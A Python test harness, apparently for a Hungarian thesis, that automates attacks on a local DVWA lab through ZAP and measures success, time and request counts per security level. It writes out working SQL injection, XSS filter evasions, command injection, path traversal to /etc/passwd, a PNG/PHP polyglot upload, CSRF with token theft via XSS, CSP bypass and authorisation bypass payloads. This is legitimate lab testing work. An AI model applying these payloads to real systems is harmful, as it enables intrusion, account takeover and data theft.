#!/usr/bin/env python3
"""Kézi (böngészős) kihasználás DVWA-n, LÁTHATÓ Firefoxban, a ZAP proxyn keresztül.

Szintenként (low/medium/high): DB-visszaállítás -> látható belépés (login.php) ->
szint kiválasztása (security.php) -> tesztek. Minden tesztnél mérjük:
siker, idő (mp), HTTP-kérések száma (ZAP History különbség), bizonyíték-képernyőkép.

Fő csoport (a szakdolgozat fő táblázata): SQL Injection, XSS (Stored), XSS (Reflected), CSRF.
Kiegészítő csoport (külön táblázat, azonos szerkezet): SQLi Blind, XSS (DOM), Command
Injection, File Inclusion, File Upload, CSP Bypass, JavaScript, Open Redirect,
Weak Session IDs, Authorisation Bypass.

A payloadok ártalmatlan bizonyítékok (alert(szám), `id`, /etc/passwd olvasás, egy
6*7-et kiíró PHP-fájl); a jelszócsere után az admin jelszó visszaáll.

Használat: manual_tests.py [--main-only] [low medium high]
Környezeti változó: DVWA_PAUSE (alap 1.2 mp) - csak bemutatási késleltetés.
"""
import datetime
import functools
import hashlib
import http.server
import json
import os
import re
import struct
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
import zlib

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from wd import Firefox, WebDriverError, x_screenshot  # noqa: E402

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))  # a csomag gyökere
T = "http://127.0.0.1/DVWA"
V = f"{T}/vulnerabilities"
OUT = f"{BASE}/reports/manual"
SHOTS = f"{OUT}/screenshots"
ATK_DIR = f"{OUT}/attacker-site"
PAY_DIR = f"{OUT}/payloads"
ATK = "http://localhost:8000"
PAUSE = float(os.environ.get("DVWA_PAUSE", "1.2"))
KEY = open(f"{BASE}/zap-api-key.txt").read().strip()
MD5_PASSWORD = "5f4dcc3b5aa765d61d8327deb882cf99"
_noproxy = urllib.request.build_opener(urllib.request.ProxyHandler({}))
RESULTS = []
LOGF = None
RUN = None          # ismételt mérésnél a kör sorszáma (--run N)


# ---------------------------------------------------------------- segédek
def now():
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def log(msg):
    line = f"{now()} {msg}"
    print(line, flush=True)
    LOGF.write(line + "\n")
    LOGF.flush()


def pause(k=1.0):
    time.sleep(PAUSE * k)


def zap(comp, typ, op, **p):
    p["apikey"] = KEY
    url = f"http://127.0.0.1:8090/JSON/{comp}/{typ}/{op}/?" + urllib.parse.urlencode(p)
    with _noproxy.open(url, timeout=120) as r:
        return json.loads(r.read())


def n_messages():
    return int(zap("core", "view", "numberOfMessages", baseurl=T)["numberOfMessages"])


def sh(*args):
    return subprocess.run(list(args), capture_output=True, text=True, check=True).stdout


def db(sql):
    return sh("mysql", "-h127.0.0.1", "-udvwa", "-pp@ssw0rd", "dvwa", "-N", "-e", sql).strip()


def phase(event, name):
    subprocess.run([f"{BASE}/scripts/phase.sh", event, name], check=True)


def wait_alert(ff, timeout=6.0):
    end = time.time() + timeout
    while time.time() < end:
        t = ff.alert_text()
        if t is not None:
            return t
        time.sleep(0.25)
    return None


def dismiss_all(ff, limit=15):
    seen = []
    for _ in range(limit):
        t = ff.alert_text()
        if t is None:
            break
        seen.append(t)
        ff.alert_accept()
        time.sleep(0.3)
    return seen


def snap(ff, path):
    """Képernyőkép: nyitott alertnél a teljes kijelzőről (látszik a dialógus), egyébként a lapról."""
    if ff.alert_text() is not None:
        x_screenshot(path)
    else:
        ff.screenshot(path)


def snap_alert(ff, path, timeout=6.0):
    t = wait_alert(ff, timeout)
    if t is not None:
        x_screenshot(path)
    else:
        ff.screenshot(path)
    dismiss_all(ff)
    return t


# ---------------------------------------------------------------- előkészítés
def make_payload_files():
    os.makedirs(PAY_DIR, exist_ok=True)
    poc = '<?php echo "DVWA-UPLOAD-POC " . (6*7); ?>\n'
    open(f"{PAY_DIR}/dvwa_poc.php", "w").write(poc)

    def chunk(kind, data):
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data) & 0xffffffff)
    png = (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
           + chunk(b"IDAT", zlib.compress(b"\x00\xff\x00\x00")) + chunk(b"IEND", b""))
    # Érvényes 1x1-es PNG, a végén PHP-kóddal (getimagesize() elfogadja)
    open(f"{PAY_DIR}/dvwa_poc_png.png", "wb").write(png + b"\n" + poc.encode())


def make_attacker_site():
    os.makedirs(ATK_DIR, exist_ok=True)
    target = f"{V}/csrf/?password_new=pwned&password_conf=pwned&Change=Change"
    page = ("<!doctype html><html><head><meta charset='utf-8'>"
            "<meta name='referrer' content='unsafe-url'><title>Nyeremeny!</title></head>"
            "<body style='font-family:sans-serif'><h1>Gratulalunk, nyert!</h1>"
            "<p>(Tamado oldal - a hatterben CSRF keres megy a DVWA-ra)</p>"
            f"<script>setTimeout(function(){{location.href='{target}'}},1500)</script></body></html>")
    open(f"{ATK_DIR}/csrf-attack.html", "w").write(page)
    # Medium bypass: a DVWA a Referer-ben a szervernevet (127.0.0.1) keresi -> fájlnévbe tesszük
    open(f"{ATK_DIR}/127.0.0.1.html", "w").write(page)
    open(f"{ATK_DIR}/evil.html", "w").write(
        "<!doctype html><title>OPEN-REDIRECT-LANDING</title>"
        "<h1>OPEN-REDIRECT-LANDING</h1><p>Kulso (tamado) oldal - ide iranyitott at a DVWA.</p>")


def start_attacker_server():
    handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=ATK_DIR)

    class Quiet(handler.func):
        def log_message(self, *a):
            pass
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 8000),
                                          functools.partial(Quiet, directory=ATK_DIR))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def login(ff, user, pw):
    ff.get(f"{T}/logout.php")
    dismiss_all(ff)
    ff.get(f"{T}/login.php")
    pause(0.6)
    ff.type("input[name=username]", user)
    pause(0.6)
    ff.type("input[name=password]", pw)
    pause(0.6)
    ff.click("input[name=Login]")
    pause(0.8)
    if "logout.php" not in ff.source:
        raise RuntimeError(f"belépés sikertelen: {user}")


def set_level(ff, level):
    ff.get(f"{T}/security.php")
    pause(0.6)
    ff.js("var s=document.querySelector('select[name=security]'); s.value=arguments[0];"
          "s.dispatchEvent(new Event('change'));", level)
    pause(0.8)
    ff.click("input[name=seclev_submit]")
    pause(0.8)
    if ff.cookies().get("security") != level:
        raise RuntimeError(f"szintváltás sikertelen: {level}")


def admin_hash():
    return db("select password from users where user='admin'")


# ---------------------------------------------------------------- teszt-keret
LOW_UNION = "1' UNION SELECT user, password FROM users#"


def control_check(ff, level, module):
    """Kontrollpróba Medium/High szinten, a mérésen kívül: átjut-e az egyszerű (Low szintű) támadás?
    Visszatérés: (kontroll-payload, blokkolta-e a védelem, megfigyelés) vagy None."""
    if level == "low":
        return None
    if module == "SQL Injection":
        if level == "medium":
            ff.get(f"{V}/sqli/"); pause(0.5)
            ff.js("var o=document.querySelector('select[name=id]').options[0];"
                  "o.value=arguments[0]; o.text=arguments[0]; o.selected=true;", LOW_UNION)
            ff.click("input[name=Submit]")
        else:
            ff.get(f"{V}/sqli/session-input.php"); pause(0.5)
            ff.type("input[name=id]", LOW_UNION); ff.click("input[name=Submit]"); pause(0.5)
            ff.get(f"{V}/sqli/")
        pause(0.5)
        leaked = MD5_PASSWORD in ff.source
        return LOW_UNION, not leaked, "a Low payload " + ("NEM jutott át" if not leaked else "ÁTJUTOTT (hash-ek a válaszban)")
    if module == "XSS (Reflected)":
        p = "<script>alert(399)</script>"
        ff.get(f"{V}/xss_r/"); pause(0.5)
        ff.type("input[name=name]", p); ff.click("form[name=XSS] input[type=submit]")
        t = wait_alert(ff, 3); dismiss_all(ff)
        return p, t != "399", "a Low payload " + ("NEM futott le" if t != "399" else "LEFUTOTT")
    if module == "XSS (Stored)":
        p = "<script>alert(498)</script>"
        ff.get(f"{V}/xss_s/"); dismiss_all(ff); pause(0.5)
        ff.type("input[name=txtName]", "kontroll"); ff.type("textarea[name=mtxMessage]", p)
        ff.click("input[name=btnSign]")
        t = wait_alert(ff, 3); dismiss_all(ff)
        ff.get(f"{V}/xss_s/"); dismiss_all(ff)
        ff.click("input[name=btnClear]"); dismiss_all(ff)
        return f"üzenet={p}", t != "498", "a Low payload " + ("NEM futott le" if t != "498" else "LEFUTOTT")
    if module == "CSRF":
        ctrl = "csrf-attack.html" if level == "medium" else "127.0.0.1.html"
        ff.get(f"{ATK}/{ctrl}"); pause(3)
        changed = admin_hash() != MD5_PASSWORD
        if changed:
            _reset_admin_password(ff)
        return f"{ATK}/{ctrl}", not changed, f"egyszerű támadó oldal ({ctrl}): " + ("elutasítva" if not changed else "ÁTMENT")
    return None


def run_test(ff, group, level, module, technique, payload, fn):
    shot = f"{SHOTS}/{level}-{module.replace(' ', '_').replace('(', '').replace(')', '')}.png"
    log(f"  -> {level} | {module}: {technique}")
    try:
        ctrl = control_check(ff, level, module)
    except Exception as e:
        ctrl = ("?", None, f"kontroll HIBA: {type(e).__name__}: {str(e)[:120]}")
        dismiss_all(ff)
    if ctrl:
        log(f"     kontroll: {ctrl[2]}")
    ph = f"{('run' + str(RUN) + ':') if RUN else ''}{level}:manual:{module.replace(' ', '_')}"
    phase("start", ph)
    m0, t0 = n_messages(), time.time()
    try:
        ok, observed = fn(shot)
    except Exception as e:  # a hibát is eredményként rögzítjük
        ok, observed = False, f"HIBA: {type(e).__name__}: {str(e)[:200]}"
        try:
            dismiss_all(ff)
            ff.screenshot(shot)
        except Exception:
            pass
    dt = time.time() - t0
    phase("end", ph)
    time.sleep(0.5)
    reqs = n_messages() - m0
    RESULTS.append({
        "run": RUN, "group": group, "level": level, "module": module, "technique": technique,
        "payload": payload, "success": bool(ok), "observed": observed,
        "seconds": round(dt, 1), "http_requests": reqs,
        "control_payload": ctrl[0] if ctrl else None,
        "control_blocked": ctrl[1] if ctrl else None,
        "control_observed": ctrl[2] if ctrl else None,
        "screenshot": os.path.relpath(shot, OUT) if os.path.exists(shot) else "",
        "utc": now(),
    })
    json.dump(RESULTS, open(f"{OUT}/results.json", "w"), indent=1, ensure_ascii=False)
    log(f"     [{'SIKER' if ok else 'NEM'}] {dt:.1f} s, {reqs} kérés | {observed[:160]}")


# ---------------------------------------------------------------- FŐ tesztek
def t_sqli(ff, level):
    union = "1' UNION SELECT user, password FROM users#"
    pay = {"low": union, "medium": "1 UNION SELECT user, password FROM users", "high": union}[level]
    tech = {"low": "UNION-alapú SQLi a GET 'id' mezőben",
            "medium": "Numerikus UNION SQLi: a legördülő lista értékének átírása (POST)",
            "high": "UNION SQLi a külön ablakos session-input.php-n (session 'id')"}[level]

    def fn(shot):
        if level == "low":
            ff.get(f"{V}/sqli/"); pause()
            ff.type("input[name=id]", pay); pause()
            ff.click("input[name=Submit]")
        elif level == "medium":
            ff.get(f"{V}/sqli/"); pause()
            ff.js("var o=document.querySelector('select[name=id]').options[0];"
                  "o.value=arguments[0]; o.text=arguments[0]; o.selected=true;", pay)
            pause()
            ff.click("input[name=Submit]")
        else:
            ff.get(f"{V}/sqli/session-input.php"); pause()
            ff.type("input[name=id]", pay); pause()
            ff.click("input[name=Submit]"); pause()
            ff.get(f"{V}/sqli/")
        pause()
        rows = re.findall(r"First name: ([^<]+)<br\s*/?>Surname: ([0-9a-f]{32})", ff.source)
        snap(ff, shot)
        ok = any(h == MD5_PASSWORD for _, h in rows)
        return ok, (f"{len(rows)} felhasználó + jelszó-hash kiolvasva "
                    f"({', '.join(u for u, _ in rows)}); admin hash = md5('password')" if ok
                    else f"nincs hash a válaszban ({len(rows)} sor)")
    return "SQL Injection", tech, pay, fn


def t_xss_r(ff, level):
    code = {"low": 301, "medium": 302, "high": 303}[level]
    pay = {"low": f"<script>alert({code})</script>",
           "medium": f"<ScRiPt>alert({code})</ScRiPt>",
           "high": f"<img src=x onerror=alert({code})>"}[level]
    tech = {"low": "Szűretlen <script> a 'name' paraméterben",
            "medium": "Kis/nagybetűs <ScRiPt> (a szűrő csak a pontos '<script>'-et törli)",
            "high": "Eseménykezelős <img onerror> (a regex csak a s-c-r-i-p-t sorozatot szűri)"}[level]

    def fn(shot):
        ff.get(f"{V}/xss_r/"); pause()
        ff.type("input[name=name]", pay); pause()
        ff.click("form[name=XSS] input[type=submit]")
        t = snap_alert(ff, shot)
        return t == str(code), (f"alert({code}) lefutott a böngészőben" if t == str(code)
                                else f"nem futott le (alert: {t})")
    return "XSS (Reflected)", tech, pay, fn


def t_xss_s(ff, level):
    code = {"low": 401, "medium": 402, "high": 403}[level]
    name, msg = {"low": ("tamado", f"<script>alert({code})</script>"),
                 "medium": (f"<ScRiPt>alert({code})</ScRiPt>", "medium"),
                 "high": (f"<img src=x onerror=alert({code})>", "high")}[level]
    tech = {"low": "Tárolt <script> az üzenet mezőben",
            "medium": "Név mező: maxlength eltávolítása + <ScRiPt> (az üzenet mező már kódolt)",
            "high": "Név mező: maxlength eltávolítása + <img onerror>"}[level]

    def fn(shot):
        ff.get(f"{V}/xss_s/"); dismiss_all(ff); pause()
        if level != "low":
            ff.js("document.getElementsByName('txtName')[0].removeAttribute('maxlength')")
            pause(0.5)
        ff.type("input[name=txtName]", name); pause(0.5)
        ff.type("textarea[name=mtxMessage]", msg); pause()
        ff.click("input[name=btnSign]")
        t1 = snap_alert(ff, shot)
        pause()
        # Perzisztencia: újratöltéskor (más látogatónál is) újra lefut
        ff.get(f"{V}/xss_s/")
        t2 = wait_alert(ff)
        dismiss_all(ff)
        stored = db("select count(*) from guestbook where name like '%alert(%' or comment like '%alert(%'")
        # Takarítás: vendégkönyv ürítése a saját gombjával (confirm elfogadva)
        ff.click("input[name=btnClear]")
        dismiss_all(ff)
        ok = t1 == str(code) and t2 == str(code)
        return ok, (f"alert({code}) beküldéskor és újratöltéskor is lefutott; DB-ben tárolva ({stored} sor); "
                    "utána vendégkönyv ürítve" if ok else f"beküldés: {t1}, újratöltés: {t2}")
    return "XSS (Stored)", tech, f"név={name} | üzenet={msg}", fn


def _reset_admin_password(ff):
    """Jelszó vissza 'password'-re az alkalmazás saját űrlapjával (látható)."""
    ff.get(f"{V}/csrf/"); pause(0.5)
    ff.type("input[name=password_new]", "password")
    ff.type("input[name=password_conf]", "password")
    pause(0.5)
    ff.click("input[name=Change]")
    pause()
    if admin_hash() != MD5_PASSWORD:   # biztonsági háló
        db(f"update users set password='{MD5_PASSWORD}' where user='admin'")
        return "jelszó visszaállítva (DB)"
    return "jelszó visszaállítva (űrlap)"


def t_csrf(ff, level):
    chain_js = ('fetch("../csrf/").then(r=>r.text()).then(t=>{var k=t.match(/user_token. value=.([0-9a-f]+)/)[1];'
                'return fetch("../csrf/?password_new=pwned&password_conf=pwned&Change=Change&user_token="+k)})'
                '.then(r=>r.text()).then(t=>{document.title=(t.indexOf("Password Changed")>0?"CSRF-CHAIN-OK":"CSRF-CHAIN-FAIL")})')
    chain_url = f"{V}/xss_d/?default=English#<script>{chain_js}</script>"
    pay = {"low": f"{ATK}/csrf-attack.html -> GET csrf/?password_new=pwned&password_conf=pwned&Change=Change",
           "medium": f"{ATK}/127.0.0.1.html (Referer tartalmazza a '127.0.0.1'-et)",
           "high": "DOM XSS (xss_d, #fragment) -> user_token kiolvasása -> jelszócsere tokennel"}[level]
    tech = {"low": "Külső támadó oldal automatikus GET kérése (nincs védelem)",
            "medium": "Referer-ellenőrzés megkerülése: a támadó oldal URL-je tartalmazza a szervernevet",
            "high": "Anti-CSRF token megkerülése XSS-láncolással (token ellopása azonos originből)"}[level]

    def fn(shot):
        notes = []
        if level == "high":
            ff.get(chain_url)
            end = time.time() + 10
            while time.time() < end and not ff.js("return document.title").startswith("CSRF-CHAIN"):
                time.sleep(0.5)
            notes.append(f"lánc: {ff.js('return document.title')}")
            ff.get(f"{V}/csrf/")
        else:
            ff.get(f"{ATK}/{'csrf-attack.html' if level == 'low' else '127.0.0.1.html'}")
            pause(3)
        snap(ff, shot)
        changed = admin_hash() == hashlib.md5(b"pwned").hexdigest()
        notes.append("admin jelszó a DB-ben = md5('pwned')" if changed else "jelszó NEM változott")
        if changed:
            notes.append(_reset_admin_password(ff))
        return changed, "; ".join(notes)
    return "CSRF", tech, pay, fn


# ---------------------------------------------------------------- KIEGÉSZÍTŐ tesztek
def t_sqli_blind(ff, level):
    if level == "medium":
        cases = [("1 AND 1=1", True), ("1 AND 1=2", False), ("1 AND SUBSTRING(VERSION(),1,2)=0x3131", True)]
    else:
        cases = [("1' AND 1=1#", True), ("1' AND 1=2#", False),
                 ("1' AND SUBSTRING(VERSION(),1,2)='11'#", True)]
    tech = {"low": "Boolean-alapú vak SQLi (GET)", "medium": "Boolean vak SQLi, numerikus, hex literál (POST lista)",
            "high": "Boolean vak SQLi a cookie-input.php által beállított 'id' sütiben"}[level]

    def submit(p):
        if level == "low":
            ff.get(f"{V}/sqli_blind/"); ff.type("input[name=id]", p); ff.click("input[name=Submit]")
        elif level == "medium":
            ff.get(f"{V}/sqli_blind/")
            ff.js("var o=document.querySelector('select[name=id]').options[0];"
                  "o.value=arguments[0]; o.text=arguments[0]; o.selected=true;", p)
            ff.click("input[name=Submit]")
        else:
            ff.get(f"{V}/sqli_blind/cookie-input.php"); ff.type("input[name=id]", p)
            ff.click("input[name=Submit]"); ff.get(f"{V}/sqli_blind/")
        pause(0.6)
        return "User ID exists" in ff.source

    def fn(shot):
        got = [(p, submit(p), exp) for p, exp in cases]
        snap(ff, shot)
        ok = all(g == e for _, g, e in got)
        return ok, "; ".join(f"{p} -> {'exists' if g else 'MISSING'}" for p, g, _ in got) + \
            (" => igaz/hamis különbség + MariaDB főverzió (11) kiolvasva" if ok else "")
    return "SQL Injection (Blind)", tech, " | ".join(p for p, _ in cases), fn


def t_xss_d(ff, level):
    code = {"low": 201, "medium": 202, "high": 203}[level]
    pay = {"low": f"?default=<script>alert({code})</script>",
           "medium": f"?default=English</option></select><img src=x onerror=alert({code})>",
           "high": f"?default=English#<script>alert({code})</script>"}[level]
    tech = {"low": "document.write() szűretlen URL-paraméterrel",
            "medium": "<select> lezárása + <img onerror> (a szerver csak '<script'-et tilt)",
            "high": "Payload a #fragmentben (nem jut el a szerver fehérlistájáig)"}[level]

    def fn(shot):
        ff.get(f"{V}/xss_d/{pay}")
        t = snap_alert(ff, shot)
        return t == str(code), f"alert({code}) lefutott" if t == str(code) else f"nem futott le ({t})"
    return "XSS (DOM)", tech, pay, fn


def t_exec(ff, level):
    pay = {"low": "127.0.0.1; id", "medium": "127.0.0.1 | id", "high": "127.0.0.1|id"}[level]
    tech = {"low": "Parancsfűzés ';'-vel", "medium": "Pipe ' | ' (a szűrő csak && és ; karaktert töröl)",
            "high": "Pipe szóköz nélkül '|' (a szűrő a '| ' sorozatot törli)"}[level]

    def fn(shot):
        ff.get(f"{V}/exec/"); pause()
        ff.type("input[name=ip]", pay); pause()
        ff.click("input[name=Submit]"); pause()
        m = re.search(r"uid=\d+\([^)]*\)[^<\n]*", ff.source)
        snap(ff, shot)
        return bool(m), m.group(0) if m else "nincs 'id' kimenet"
    return "Command Injection", tech, pay, fn


def t_fi(ff, level):
    pay = {"low": "../../../../../../etc/passwd",
           "medium": "....//....//....//....//....//....//etc/passwd",
           "high": "file:///etc/passwd"}[level]
    tech = {"low": "Path traversal", "medium": "Nem rekurzív '../' szűrés megkerülése ('....//')",
            "high": "file:// séma (a fnmatch('file*') ellenőrzés átengedi)"}[level]

    def fn(shot):
        ff.get(f"{V}/fi/?page=" + urllib.parse.quote(pay, safe="/:.")); pause()
        m = re.search(r"root:x:0:0:[^\n<]*", ff.source)
        snap(ff, shot)
        return bool(m), (m.group(0) + " (/etc/passwd beolvasva)") if m else "nincs /etc/passwd tartalom"
    return "File Inclusion", tech, pay, fn


def t_upload(ff, level):
    tech = {"low": "PHP-fájl feltöltése és futtatása",
            "medium": "Content-Type hamisítás a ZAP Replacerrel (application/x-php -> image/png)",
            "high": "PNG+PHP poliglott feltöltése, futtatás a File Inclusion (file://) sebezhetőséggel"}[level]
    pay = {"low": "dvwa_poc.php", "medium": "dvwa_poc.php + Content-Type: image/png",
           "high": "dvwa_poc_png.png + fi/?page=file:///var/www/html/DVWA/hackable/uploads/dvwa_poc_png.png"}[level]
    rule = "DVWA upload MIME tamper"

    def upload(path):
        ff.get(f"{V}/upload/"); pause()
        ff.type("input[name=uploaded]", path, clear=False); pause()
        ff.click("input[name=Upload]"); pause()
        return "succesfully uploaded" in ff.source

    def fn(shot):
        notes = []
        if level == "low":
            up = upload(f"{PAY_DIR}/dvwa_poc.php")
            ff.get(f"{T}/hackable/uploads/dvwa_poc.php")
        elif level == "medium":
            notes.append("kontroll (.php hamisítás nélkül): " +
                         ("ÁTMENT" if upload(f"{PAY_DIR}/dvwa_poc.php") else "elutasítva"))
            zap("replacer", "action", "addRule", description=rule, enabled="true",
                matchType="REQ_BODY_STR", matchRegex="true",
                matchString=r'(filename="dvwa_poc\.php"\r\nContent-Type: )[^\r\n]+',
                replacement="$1image/png", initiators="")
            try:
                up = upload(f"{PAY_DIR}/dvwa_poc.php")
            finally:
                zap("replacer", "action", "removeRule", description=rule)
            ff.get(f"{T}/hackable/uploads/dvwa_poc.php")
        else:
            notes.append("kontroll (.php): " + ("ÁTMENT" if upload(f"{PAY_DIR}/dvwa_poc.php") else "elutasítva"))
            up = upload(f"{PAY_DIR}/dvwa_poc_png.png")
            ff.get(f"{V}/fi/?page=file:///var/www/html/DVWA/hackable/uploads/dvwa_poc_png.png")
        pause()
        ran = "DVWA-UPLOAD-POC 42" in ff.source
        snap(ff, shot)
        notes.insert(0, f"feltöltés: {'sikeres' if up else 'elutasítva'}")
        notes.append("szerveroldali PHP lefutott (6*7=42 a válaszban)" if ran else "a kód nem futott le")
        return up and ran, "; ".join(notes)
    return "File Upload", tech, pay, fn


def t_csp(ff, level):
    code = {"low": 501, "medium": 502, "high": 503}[level]
    pay = {"low": f"source/jsonp.php?callback=alert({code})",
           "medium": f'<script nonce="TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=">alert({code})</script>',
           "high": f'<script src="source/jsonp.php?callback=alert({code})"></script>'}[level]
    tech = {"low": "Engedélyezett forrás ('self') JSONP végpontja mint script",
            "medium": "Statikus (újrahasznosítható) CSP nonce",
            "high": "Rejtett 'include' POST mező + saját origin JSONP callback"}[level]

    def fn(shot):
        ff.get(f"{V}/csp/"); pause()
        if level == "high":
            ff.js("var i=document.createElement('input');i.type='hidden';i.name='include';"
                  "i.value=arguments[0];document.forms['csp'].appendChild(i);document.forms['csp'].submit();", pay)
        else:
            ff.type("#include", pay); pause()
            ff.click("form[name=csp] input[type=submit]")
        t = snap_alert(ff, shot)
        return t == str(code), f"alert({code}) lefutott a CSP ellenére" if t == str(code) else f"blokkolva ({t})"
    return "CSP Bypass", tech, pay, fn


def t_js(ff, level):
    call = {"low": "generate_token()", "medium": "do_elsesomething('XX')",
            "high": "token_part_1('ABCD',44); token_part_2('XX')"}[level]
    tech = {"low": "Kliensoldali token újragenerálása (md5(rot13))", "medium": "Kliensoldali függvény hívása konzolból",
            "high": "Obfuszkált függvények sorrendben hívása (token_part_3 a Submitra fut)"}[level]

    def fn(shot):
        ff.get(f"{V}/javascript/"); pause()
        ff.type("#phrase", "success"); pause(0.5)
        ff.js(call); pause(0.5)
        ff.click("#send"); pause()
        ok = "Well done!" in ff.source
        snap(ff, shot)
        return ok, "'Well done!' - érvényes token a 'success' kifejezéshez" if ok else "érvénytelen token"
    return "JavaScript", tech, f"phrase=success; {call}", fn


def t_open_redirect(ff, level):
    pay = {"low": f"{ATK}/evil.html", "medium": "//localhost:8000/evil.html",
           "high": f"{ATK}/evil.html?info.php"}[level]
    tech = {"low": "Tetszőleges abszolút URL", "medium": "Protokoll-relatív URL (http(s):// tiltva)",
            "high": "'info.php' beillesztése a cél URL-be (strpos-ellenőrzés)"}[level]

    def fn(shot):
        ff.get(f"{V}/open_redirect/source/{level}.php?redirect=" + urllib.parse.quote(pay, safe=""))
        pause()
        ok = ff.url.startswith(ATK) and "OPEN-REDIRECT-LANDING" in ff.source
        snap(ff, shot)
        return ok, f"átirányítva ide: {ff.url}"
    return "Open Redirect", tech, pay, fn


def t_weak_id(ff, level):
    tech = {"low": "Szekvenciális süti-érték", "medium": "Unix időbélyeg mint süti",
            "high": "md5(szekvenciális számláló)"}[level]

    def fn(shot):
        ff.get(f"{V}/weak_id/"); pause(0.5)
        for _ in range(4):
            ff.click("input[type=submit]"); pause(0.6)
        snap(ff, shot)
        vals = []
        msgs = zap("core", "view", "messages", baseurl=f"{V}/weak_id/")["messages"]
        for m in msgs:
            if m["requestHeader"].startswith("POST"):
                vals += re.findall(r"(?im)^Set-Cookie: dvwaSession=([^;\r\n]+)", m["responseHeader"])
        vals = vals[-4:]
        if level == "low":
            nums = [int(v) for v in vals]
            ok = len(nums) == 4 and all(b - a == 1 for a, b in zip(nums, nums[1:]))
            why = "egymást követő egészek"
        elif level == "medium":
            nums = [int(v) for v in vals]
            ok = len(nums) == 4 and all(abs(n - time.time()) < 600 for n in nums)
            why = "aktuális Unix időbélyegek"
        else:
            table = {hashlib.md5(str(i).encode()).hexdigest(): i for i in range(1, 10001)}
            nums = [table.get(v) for v in vals]
            ok = len(nums) == 4 and None not in nums and all(b - a == 1 for a, b in zip(nums, nums[1:]))
            why = f"md5 visszafejtve: {nums}"
        return ok, f"dvwaSession értékek: {vals} -> {why if ok else 'nem jósolható'}"
    return "Weak Session IDs", tech, "Generate x4, Set-Cookie elemzés (ZAP History)", fn


def t_authbypass(ff, level):
    tech = {"low": "Nem admin (gordonb) eléri az admin felhasználókezelőt",
            "medium": "Az oldal tiltott, de a get_user_data.php API nem ellenőriz",
            "high": "change_user_details.php nem admin felhasználóval (adatmódosítás)"}[level]

    def fetch(url, body=None):
        return ff.js_async(
            "var cb=arguments[arguments.length-1];"
            "var o=arguments[1]?{method:'POST',headers:{'Content-Type':'application/json'},body:arguments[1]}:{};"
            "fetch(arguments[0],o).then(r=>r.text()).then(cb).catch(e=>cb('ERR '+e));", url, body)

    def fn(shot):
        notes = []
        login(ff, "gordonb", "abc123")
        try:
            ff.get(f"{V}/authbypass/"); pause(1.5)
            page_blocked = "Unauthorised" in ff.source
            if level == "low":
                rows = len(ff.finds("#user_table tr")) - 1
                ok = not page_blocked and rows >= 5
                notes.append(f"admin oldal megnyílt gordonb-ként, {rows} felhasználó sor")
                snap(ff, shot)
            elif level == "medium":
                data = fetch(f"{V}/authbypass/get_user_data.php")
                ok = page_blocked and "admin" in data and "Access denied" not in data
                notes.append(f"oldal: {'Unauthorised' if page_blocked else 'nyitva'}; API: {data[:80]}...")
                ff.get(f"{V}/authbypass/get_user_data.php"); pause()
                snap(ff, shot)
            else:
                denied = fetch(f"{V}/authbypass/get_user_data.php")
                res = fetch(f"{V}/authbypass/change_user_details.php",
                            json.dumps({"id": 3, "first_name": "Hacked", "surname": "ByGordon"}))
                changed = db("select concat(first_name,' ',last_name) from users where user_id=3")
                ok = '"ok"' in res and changed == "Hacked ByGordon"
                notes.append(f"get_user_data: {denied[:60]}; change_user_details: {res[:60]}; DB: {changed}")
                ff.js("document.body.innerHTML='<pre style=\"font-size:18px\">'+arguments[0]+'</pre>'",
                      "\n".join(notes))
                snap(ff, shot)
        finally:
            login(ff, "admin", "password")
            set_level(ff, level)
        return ok, "; ".join(notes)
    return "Authorisation Bypass", tech, "gordonb / abc123", fn


MAIN = [t_sqli, t_xss_s, t_xss_r, t_csrf]
EXTRA = [t_sqli_blind, t_xss_d, t_exec, t_fi, t_upload, t_csp, t_js, t_open_redirect, t_weak_id, t_authbypass]


def main():
    global LOGF, OUT, SHOTS, RUN
    args = sys.argv[1:]
    main_only = "--main-only" in args
    if "--run" in args:
        i = args.index("--run")
        RUN = int(args[i + 1])
        del args[i:i + 2]
        OUT = f"{BASE}/reports/runs/run{RUN}/manual"
        SHOTS = f"{OUT}/screenshots"
    levels = [a for a in args if not a.startswith("--")] or ["low", "medium", "high"]
    os.makedirs(SHOTS, exist_ok=True)
    LOGF = open(f"{OUT}/run.log", "a")
    if os.path.exists(f"{OUT}/results.json"):
        RESULTS.extend(json.load(open(f"{OUT}/results.json")))
    make_payload_files()
    make_attacker_site()
    srv = start_attacker_server()

    # ZAP: külön munkamenet a kézi forgalomnak; forced user ki, szint-Replacer ki
    zap("core", "action", "newSession",
        name=f"{BASE}/reports/zap-session/dvwa-{('run' + str(RUN) + '-') if RUN else ''}manual", overwrite="true")
    zap("forcedUser", "action", "setForcedUserModeEnabled", boolean="false")
    for r in zap("replacer", "view", "rules")["rules"]:
        if r["description"].startswith("DVWA "):
            zap("replacer", "action", "removeRule", description=r["description"])

    ff = Firefox(log_path=f"{BASE}/reports/geckodriver.log")
    try:
        for level in levels:
            log(f"=== KÉZI TESZTEK: {level.upper()} ===")
            log("  " + sh(f"{BASE}/scripts/db.sh", "uploads-clean", f"manual-{level}").strip())
            log("  " + sh(f"{BASE}/scripts/db.sh", "restore").replace("\n", " ").strip())
            phase("start", f"{('run' + str(RUN) + ':') if RUN else ''}{level}:manual")
            login(ff, "admin", "password")
            set_level(ff, level)
            log(f"  belépve (admin), szint: {level}")
            groups = [("fő", MAIN)] + ([] if main_only else [("kiegészítő", EXTRA)])
            for group, tests in groups:
                for t in tests:
                    module, tech, pay, fn = t(ff, level)
                    run_test(ff, group, level, module, tech, pay, fn)
            phase("end", f"{('run' + str(RUN) + ':') if RUN else ''}{level}:manual")
            sh(f"{BASE}/scripts/db.sh", "snapshot", f"after-manual-{('run' + str(RUN) + '-') if RUN else ''}{level}")
    finally:
        ff.quit()
        srv.shutdown()
    log("KÉZI TESZTEK KÉSZ")


if __name__ == "__main__":
    main()
